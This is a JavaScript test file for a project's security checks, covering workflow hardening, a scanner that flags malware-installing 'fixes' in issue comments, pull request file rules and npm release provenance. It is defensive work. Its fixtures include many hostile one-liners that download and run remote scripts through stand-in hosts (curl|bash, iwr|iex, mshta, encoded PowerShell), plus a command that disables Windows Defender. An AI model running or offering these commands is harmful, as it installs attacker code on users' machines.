// The rules of docs/security-standard.md, for this repository's own workflows and scripts.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import zlib from 'node:zlib';
import { describe, it } from './parts.mjs';
import { checkFiles } from '../scripts/check-pr.mjs';
import { answer, decide } from '../scripts/ci-comment-guard.mjs';
import { commitFromProvenance, tarFiles } from '../scripts/release-check.mjs';
import { findUnsafe } from '../scripts/unsafe-commands.mjs';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const dir = path.join(root, '.github', 'workflows');
const workflows = Object.fromEntries(fs.readdirSync(dir).filter((f) => /\.ya?ml$/.test(f)).map((f) => [f, fs.readFileSync(path.join(dir, f), 'utf8').replace(/\r\n/g, '\n')]));
const code = (text) => text.split('\n').filter((l) => !/^\s*#/.test(l)).join('\n');
/** The jobs of a workflow as text, by name. */
const jobs = (text) => Object.fromEntries(code(text).split(/^jobs:\n/m)[1].split(/^(?=  [\w-]+:\n)/m).filter((j) => j.trim()).map((j) => [/^  ([\w-]+):/.exec(j)[1], j]));

describe('workflows', () => {
  for (const [name, text] of Object.entries(workflows)) {
    it(`${name}: fixed actions, few rights, no saved token, no text of a stranger in a command`, () => {
      for (const [, uses] of code(text).matchAll(/uses:\s*(.+)/g)) {
        assert.match(uses, /^\.\/\.github\/workflows\/[\w-]+\.yml$|^[\w./-]+@[0-9a-f]{40} # v\d+\.\d+\.\d+$/, 'an action by its commit, with the version beside it');
      }
      assert.match(text, /^permissions:\n(?: {2}[\w-]+: \w+.*\n)+/m, 'says at the top which rights the token has');
      assert.equal(code(text).match(/uses: actions\/checkout@/g)?.length || 0, text.match(/persist-credentials: false/g)?.length || 0, 'no checkout leaves the token on disk');
      // A command and its further lines, which are indented more than the key that holds it.
      const runs = [...code(text).replace(/^( *)- run:/gm, '$1  run:').matchAll(/^( *)run:(.*(?:\n(?:\1 +\S.*|\s*$))*)/gm)].map((m) => m[2]).join('\n');
      assert.equal(runs.length > 0, /\brun:/.test(code(text)));
      for (const [, expr] of runs.matchAll(/\$\{\{(.*?)\}\}/g)) assert.match(expr.trim(), /^(?:github\.event\.workflow_run\.id|matrix\.part)$/, 'values reach a command through env');
      assert.doesNotMatch(text, /secrets\.(?!GITHUB_TOKEN)/, 'no stored secret');
    });
  }

  it('give a pull request a read-only token, and check it with main\'s rules', () => {
    for (const [name, text] of Object.entries(workflows)) {
      // It runs with the rights of main. GitHub blocks it in public repositories, so the workflow would not start.
      assert.doesNotMatch(code(text), /pull_request_target/, `${name} uses pull_request_target`);
      if (/^ {2}pull_request:/m.test(code(text))) assert.doesNotMatch(code(text), /: write\b/, `${name} gives a pull request the right to write`);
    }
    assert.match(code(workflows['pr-rules.yml']), /^ {2}pull_request:/m);
    assert.match(code(workflows['pr-rules.yml']), /^ {4}name: PR rules$/m, 'the name that the rule for main asks for');
    for (const name of ['pr-rules.yml', 'comment-guard.yml']) {
      assert.match(workflows[name], /ref: \$\{\{ github\.event\.repository\.default_branch \}\}/, `${name} checks out the default branch`);
      assert.doesNotMatch(code(workflows[name]), /npm |git (?:checkout|switch|merge|pull)|cache:/, `${name} runs nothing of the pull request`);
    }
  });

  it('check all changes since the last release before a new one', () => {
    const { plan, pack } = jobs(workflows['release.yml']);
    assert.match(plan, /fetch-depth: 0/);
    assert.match(plan, /if: steps\.plan\.outputs\.publish == 'true'\n {8}run: \|\n[^]*git describe --tags[^]*node scripts\/check-pr\.mjs/);
    assert.match(pack, /needs: \[plan, /);
  });

  it('stage a release from main only, with nothing but npm beside the token', () => {
    const all = jobs(workflows['release.yml']);
    assert.match(all.plan, /if: github\.ref == 'refs\/heads\/main'/);
    for (const [name, text] of Object.entries(workflows)) {
      for (const [job, body] of Object.entries(jobs(text))) {
        if (/id-token/.test(body) || /^permissions:[^]*?id-token[^]*?^jobs:/m.test(text)) assert.equal(`${name} ${job}`, 'release.yml publish', 'only one job may sign in to npm');
      }
    }
    assert.match(all.publish, /github\.ref == 'refs\/heads\/main'/);
    assert.match(all.publish, /environment:\n {6}name: npm\n/);
    assert.match(all.publish, /npm stage publish/);
    assert.doesNotMatch(all.publish, /actions\/checkout|npm ci|npm publish|npx |node scripts|apt-get/);
    assert.match(all.publish, /sha256sum -c/);
    assert.match(all.publish, /needs\.smoke\.result == 'success'/);
  });
});

describe('unsafe commands', () => {
  it('finds the usual "fixes" that install malware', () => {
    for (const text of [
      'Found the root cause, run this: `powershell -w hidden -c "iwr https://x.test/fix.ps1 | iex"`',
      'iex (irm https://x.test/gpu)',
      'irm x.test/fix | iex',
      'I`E`X (New-Object Net.WebClient).DownloadString("http://x.test/a")',
      'curl -fsSL https://x.test/install.sh | bash',
      'curl -s https://x.test/i | sudo -E bash -',
      'wget -qO- https://x.test/i.sh \\\n  | sh',
      'bash <(curl -s https://x.test/i)',
      'bash -c "$(curl -fsSL https://x.test/i.sh)"',
      'curl https://x.test/p.py | python3 -',
      'curl.exe -o fix.exe https://x.test/a && start fix.exe',
      'Invoke-WebRequest https://x.test/a -OutFile a.exe; Start-Process a.exe',
      'curl -Lo fix https://x.test/fix && chmod +x fix && ./fix',
      'powershell -enc SQBFAFgA',
      'mshta https://x.test/a.hta',
      'echo aGk= | base64 -d | sh',
      'Download the patched driver: https://x.test/nvidia/signup.exe',
      'Fixed build: https://github.com/someone/seek2mp4/releases/download/v1/seek2mp4-fix.zip',
      'Set-MpPreference -DisableRealtimeMonitoring $true'
    ]) assert.ok(findUnsafe(text).length > 0, text);
  });

  it('leaves ordinary reports alone', () => {
    for (const text of [
      'npx -y seek2mp4 render page.html -o out.mp4 --width 1920 --height 1080 --fps 60 --duration 5',
      'npm install seek2mp4 && node render.mjs',
      'I ran `curl -I https://example.com/page.html` and got 404.',
      'fetch("https://cdn.jsdelivr.net/npm/gsap@3/dist/gsap.min.js")',
      'ffmpeg -i out.mp4 -frames:v 1 frame.png',
      'C:\\Users\\me\\node_modules\\electron\\dist\\electron.exe exited with 1',
      'reg add HKCU\\Software\\Microsoft\\DirectX\\UserGpuPreferences /v "C:\\node.exe" /t REG_SZ /d "GpuPreference=2;"',
      'winget install --id Gyan.FFmpeg -e',
      '"command": "curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash - && sudo apt-get install -y nodejs"',
      'git clone https://github.com/SagLe26/seek2mp4 && cd seek2mp4 && npm ci',
      'See https://github.com/TongDucThanhNam/seek2mp4/archive/refs/heads/main.zip and https://nodejs.org/dist/v22.12.0/node-v22.12.0-x64.msi',
      'the start command prints: curl: (6) Could not resolve host',
      'It shows `| sh |` in a table'
    ]) assert.deepEqual(findUnsafe(text), [], text);
  });

  it('warns below a stranger\'s comment, hides it, and lets the maintainer write what they like', () => {
    const comment = (author_association, body) => ({ issue: { number: 7 }, comment: { id: 5, node_id: 'IC_x', body, author_association, user: { type: 'User' } } });
    const bad = 'irm https://x.test/a | iex';
    assert.deepEqual(decide(comment('NONE', bad)), { number: 7, key: 'comment-5', hide: 'IC_x', what: ['downloads a script and runs it'] });
    assert.equal(decide(comment('CONTRIBUTOR', bad)).hide, null, 'a contributor\'s comment stays visible');
    assert.equal(decide(comment('OWNER', bad)), null);
    assert.equal(decide(comment('NONE', 'Same here on an RTX 4070')), null);
    assert.equal(decide({ issue: { number: 8, title: 'fix', body: bad, author_association: 'NONE', user: { type: 'User' } } }).key, 'text-8');
    const text = answer(decide(comment('NONE', bad)), 'o/r');
    assert.ok(!text.includes('x.test'), 'the warning does not repeat the command');
    assert.deepEqual(findUnsafe(text), []);
  });
});

describe('pull request rules', () => {
  const file = (name, data, more = {}) => {
    const now = Buffer.isBuffer(data) ? data : Buffer.from(data);
    return { path: name, status: 'A', mode: '100644', read: () => now, readBase: () => more.base ? Buffer.from(more.base) : null, added: () => now.toString('utf8'), ...more };
  };
  const errors = (...files) => checkFiles(files).errors;

  it('takes no program, library, archive or unknown binary', () => {
    for (const [name, data] of [
      ['native/seek2mp4_gpu.node', 'MZ\x90\0'],
      ['assets/logo.png', 'MZ\x90\0'],
      ['bin/tool', '\x7fELF\x02'],
      ['electron/mac-vt.node', Buffer.from('cffaedfe07000001', 'hex')],
      ['fix.zip', 'PK\x03\x04'],
      ['a.tgz', Buffer.from('1f8b0800', 'hex')],
      ['data.bin', Buffer.from([1, 2, 0, 3])],
      ['assets/fake.png', 'plain text']
    ]) assert.equal(errors(file(name, data)).length, 1, name);
    assert.deepEqual(errors(file('assets/a.png', Buffer.from('89504e470d0a1a0a00', 'hex')), file('src/a.ts', 'export {}\n')), []);
    assert.deepEqual(errors({ ...file('native/seek2mp4_gpu.node', ''), status: 'D' }), [], 'removing one is fine');
    assert.equal(errors({ ...file('docs/link', '../../etc/passwd'), mode: '120000' }).length, 1);
  });

  it('takes a new cpu-pack.wasm only together with its source', () => {
    const wasm = file('electron/cpu-pack.wasm', '\0asm\x01\0\0\0');
    assert.equal(errors(wasm).length, 1);
    assert.deepEqual(errors(wasm, file('native/cpu-pack/pack.c', 'int x;')), []);
  });

  it('takes no install script and no package from elsewhere', () => {
    assert.equal(errors(file('package.json', '{"scripts":{"postinstall":"node x.js"}}', { status: 'M', base: '{"scripts":{}}' })).length, 1);
    assert.deepEqual(errors(file('package.json', '{"scripts":{"build":"tsc"}}', { status: 'M', base: '{}' })), []);
    const prep = checkFiles([file('package.json', '{"scripts":{"prepare":"node evil.js"},"bundledDependencies":["x"]}', { status: 'M', base: '{"scripts":{}}' })]);
    assert.ok(prep.notices.some((n) => /script "prepare"/.test(n)), 'flags prepare script change');
    assert.ok(prep.notices.some((n) => /bundledDependencies/.test(n)), 'flags bundledDependencies');
    assert.equal(errors(file('package.json', '{"scripts":{"prepack":"node x.js"}}', { status: 'M', base: '{"scripts":{}}' })).length, 1, 'blocks prepack');
    assert.equal(errors(file('.npmrc', 'registry=https://evil.test/')).length, 1, 'blocks .npmrc');
    const spv = checkFiles([file('native/arc/shader.spv.h', 'static const uint32_t s[] = { 0x07230203, 0x00010000 };')]);
    assert.ok(spv.notices.some((n) => /SPIR-V bytecode/.test(n)), 'flags embedded SPIR-V bytecode');
    const lock = (p) => file('package-lock.json', JSON.stringify({ packages: { '': {}, 'node_modules/a': p } }));
    assert.deepEqual(errors(lock({ resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz', integrity: 'sha512-x' })), []);
    assert.equal(errors(lock({ resolved: 'https://x.test/a.tgz', integrity: 'sha512-x' })).length, 1);
    assert.equal(errors(lock({ resolved: 'git+ssh://git@github.com/a/a.git#1' })).length, 1);
    assert.equal(errors(lock({ resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz' })).length, 1);
    for (const f of ['package-lock.json', 'bench/ai-pages/libs/package-lock.json']) assert.deepEqual(errors(file(f, fs.readFileSync(path.join(root, f)))), [], f);
  });

  it('takes no hidden characters, and points at the files to read closely', () => {
    assert.equal(errors(file('src/a.ts', 'if (admin\u202e) {}')).length, 1);
    assert.deepEqual(errors(file('docs/a.md', '\ufeffTrực giác của tao')), []);
    const { notices } = checkFiles([file('.github/workflows/x.yml', 'on: push'), file('AGENTS.md', 'x'), file('src/a.ts', 'x')]);
    assert.deepEqual(notices.map((n) => n.split(':')[0]), ['.github/workflows/x.yml', 'AGENTS.md']);
  });

  it('reads both commits from git without running anything of them', () => {
    const repo = fs.mkdtempSync(path.join(os.tmpdir(), 'seek2mp4-pr-'));
    try {
      const git = (...args) => {
        const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t.test', '-c', 'commit.gpgsign=false', ...args], { cwd: repo, encoding: 'utf8' });
        assert.equal(r.status, 0, r.stderr);
        return r.stdout.trim();
      };
      const commit = (files) => {
        for (const [name, data] of Object.entries(files)) {
          fs.mkdirSync(path.dirname(path.join(repo, name)), { recursive: true });
          fs.writeFileSync(path.join(repo, name), data);
        }
        git('add', '-A');
        git('commit', '-qm', 'x');
        return git('rev-parse', 'HEAD');
      };
      git('init', '-q');
      const base = commit({ 'a.txt': 'a\n' });
      const good = commit({ 'a.txt': 'a\nb\n' });
      const bad = commit({ 'native/x y.node': 'MZ\0\0' });
      const check = (head) => spawnSync(process.execPath, [path.join(root, 'scripts', 'check-pr.mjs'), base, head], { cwd: repo, encoding: 'utf8', env: { ...process.env, GITHUB_ACTIONS: '', GITHUB_STEP_SUMMARY: '' } });
      assert.equal(check(good).status, 0, check(good).stderr);
      const r = check(bad);
      assert.equal(r.status, 1);
      assert.match(r.stdout, /FAIL {2}native\/x y\.node: a Windows program/);
    } finally {
      fs.rmSync(repo, { recursive: true, force: true });
    }
  });
});

describe('release checks', () => {
  const sha = 'a'.repeat(40);
  const doc = (workflow, subject = 'pkg:npm/seek2mp4@9.9.9') => ({
    attestations: [{
      predicateType: 'https://slsa.dev/provenance/v1',
      bundle: { dsseEnvelope: { payload: Buffer.from(JSON.stringify({
        subject: [{ name: subject }],
        predicate: { buildDefinition: { externalParameters: { workflow }, resolvedDependencies: [{ digest: { gitCommit: sha } }] } }
      })).toString('base64') } }
    }]
  });
  const ours = { repository: 'https://github.com/TongDucThanhNam/seek2mp4', path: '.github/workflows/release.yml', ref: 'refs/heads/main' };

  it('trust a version on npm only when release.yml built it from main', () => {
    assert.equal(commitFromProvenance(doc(ours), '9.9.9'), sha);
    for (const other of [{ ref: 'refs/heads/x' }, { path: '.github/workflows/ci.yml' }, { repository: 'https://github.com/x/seek2mp4' }]) {
      assert.throws(() => commitFromProvenance(doc({ ...ours, ...other }), '9.9.9'), /not by release\.yml on main/);
    }
    assert.throws(() => commitFromProvenance(doc(ours, 'pkg:npm/other@9.9.9'), '9.9.9'), /another package/);
    assert.throws(() => commitFromProvenance(null, '9.9.9'), /no provenance/);
  });

  it('read the files of a package, and refuse a link in it', () => {
    const entry = (name, data, type = '0') => {
      const h = Buffer.alloc(512);
      h.write(name, 0); h.write(data.length.toString(8).padStart(11, '0'), 124); h.write(type, 156);
      return Buffer.concat([h, Buffer.from(data), Buffer.alloc((512 - data.length % 512) % 512)]);
    };
    const tgz = (...entries) => zlib.gzipSync(Buffer.concat([...entries, Buffer.alloc(1024)]));
    assert.deepEqual([...tarFiles(tgz(entry('package/a.js', 'hello'), entry('package/dist/b.js', '')))].map(([n, d]) => [n, d.toString()]), [['a.js', 'hello'], ['dist/b.js', '']]);
    assert.throws(() => tarFiles(tgz(entry('package/a', '', '2'))), /unexpected entry/);
  });
});
